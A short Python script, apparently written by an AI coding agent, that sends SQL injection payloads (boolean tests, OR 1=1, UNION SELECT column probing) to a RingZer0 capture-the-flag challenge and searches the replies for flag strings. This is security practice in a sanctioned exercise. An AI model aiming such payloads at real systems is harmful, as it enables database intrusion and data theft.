#!/usr/bin/env python3
import re
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10356/"


def get(payload):
    url = BASE + "?" + urllib.parse.urlencode({"id": payload})
    req = urllib.request.Request(url, headers={"User-Agent": "codex-ctf-id-probe/1.0"})
    try:
        with urllib.request.urlopen(req, timeout=8) as r:
            return r.status, r.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", errors="replace")


def clean(s):
    return re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", s)).strip()


def main():
    payloads = [
        "1", "2", "1'", "1 AND 1=1", "1 AND 1=2", "1 OR 1=1", "0 OR 1=1",
        "1 UNION SELECT 1", "1 UNION SELECT 1,2", "1 UNION SELECT 1,2,3",
        "1 UNION SELECT 1,2,3,4", "1 UNION SELECT 1,2,3,4,5",
        "-1 UNION SELECT 1,2,3,4", "-1 UNION SELECT 1,2,3,4,5",
    ]
    for payload in payloads:
        status, text = get(payload)
        flagish = re.findall(r"FLAG-[A-Za-z0-9_-]+|[A-Z0-9_]+\\{[^}]+\\}", clean(text))
        print(f"\n=== id={payload!r} status={status} len={len(text)} flagish={flagish}")
        print(clean(text)[:1400])


if __name__ == "__main__":
    main()
